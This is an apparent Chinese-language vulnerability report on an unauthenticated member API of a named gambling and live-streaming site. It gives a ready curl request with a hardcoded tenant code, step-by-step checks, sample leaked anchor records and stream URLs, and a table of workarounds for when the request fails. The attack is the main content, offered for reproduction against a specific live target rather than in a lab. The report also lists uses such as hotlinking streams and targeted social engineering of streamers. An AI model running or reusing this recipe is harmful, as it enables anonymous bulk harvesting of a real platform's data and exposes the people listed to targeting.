# 2g93.cc /clientapi/LIVE-MEMBER/noauth/anchorRoom/onlineList —— 仅凭 x-tenant-code 头零认证批量读取租户全量房间清单与直播流地址

## 适用条件
- 目标为多租户 H5 博彩/直播平台，会员 API 前缀 `/clientapi/LIVE-MEMBER/*`，租户由请求头 `x-tenant-code` 决定。
- **无需账号、无需 x-auth-token、无需 SM2 加密体**；该接口 `response-encrypt: false`，直接回明文 JSON。
- 租户码从公开前端取：首页内联 base64 配置块（`window._d(...)`）的 `env.tenant`，或前端 chunk 里 `tenantCode:"XXXX"` / `tenant==="XXXX"` 常量；本目标 `9BYL` 即硬编码常量之一。

## 请求
```
POST /clientapi/LIVE-MEMBER/noauth/anchorRoom/onlineList HTTP/1.1
Host: 2g93.cc
x-tenant-code: 9BYL
x-timestamp: <ms>
content-type: application/json;charset=UTF-8

{"currentPage":1,"pageSize":500}
```
```
TS=$(date +%s%3N)
curl -sk --noproxy '*' -X POST "https://2g93.cc/clientapi/LIVE-MEMBER/noauth/anchorRoom/onlineList" \
  -H "x-tenant-code: 9BYL" -H "x-timestamp: $TS" \
  -H 'content-type: application/json;charset=UTF-8' \
  -d '{"currentPage":1,"pageSize":500}'
```

## 判据（三发，缺一不可）
1) **基线**：去掉 `x-tenant-code`，同请求 → `302` / `len=0`（网关缺租户头直接丢弃），证明该头是唯一路由/准入判据，不是可有可无的附加头。
2) **阳性**：仅带 `x-tenant-code: 9BYL`（无 token）→ `200`，`response-encrypt: false`，明文
   `{"success":true,"code":"200","totalNum":"699","totalPage":140,"items":[{"roomId":"145","tenantCode":"9BYL","roomName":"挑战赛游戏","channelName":"观影区","anchorAccno":"<32hex>","nickName":"...","roomStatus":9,"payStatus":1,"payAmount":"0.000","liveStatus":"3","forbidEnter":"1","clientAddress":"https://<id>.global.cdnfastest.com/live/live1/playlist.m3u8"} ...]}`
3) **全量**：`pageSize=500` 两页 = page1 500 条 + page2 199 条 = **699 条唯一 roomId**。
4) **放大面**：`clientAddress` 共 **336 种取值**，其中 **370+ 条为非空 HLS 直链**（形如
   `https://2335664705.global.cdnfastest.com/live/live1/playlist.m3u8`、
   `https://2335340245.global.cdnfastest.com/live/liveout/playlist.m3u8`）。

## 影响边界
- 泄露：全量主播目录（roomId / roomName / nickName / anchorAccno / channelName）+ 真实直播流地址 → 可匿名批量抓取，用于主播目录测绘、竞品监控、直播流盗链、按主播定向社工。
- 不含：会员资金、身份、订单数据；本目标 699 条均为离线壳（`liveStatus=3` / `forbidEnter=1` / `roomStatus=9` / `payAmount=0.000`），不影响「零认证批量读取」的定性。
- 取证时**不要访问任何第三方 CDN 地址**，只从响应字段登记 URL 字符串。

## 失败时的常见原因
| 现象 | 原因 / 处置 |
|---|---|
| 302 / len=0 | 缺 `x-tenant-code`，或租户码不存在被网关丢弃；改从首页配置块取本租户码 |
| 200 但 totalNum=0 | 租户有效但无房间；换租户码或确认分页参数名 |
| 401 / 403 / 强制 x-auth-token | 站点已补鉴权，本结论不成立 |
| 响应为密文 | 该实例开启 `response-encrypt`，需按前端算法解密；本目标为 false |
| pageSize 被截断 | 按 totalPage 翻页，别假设单页能取全 |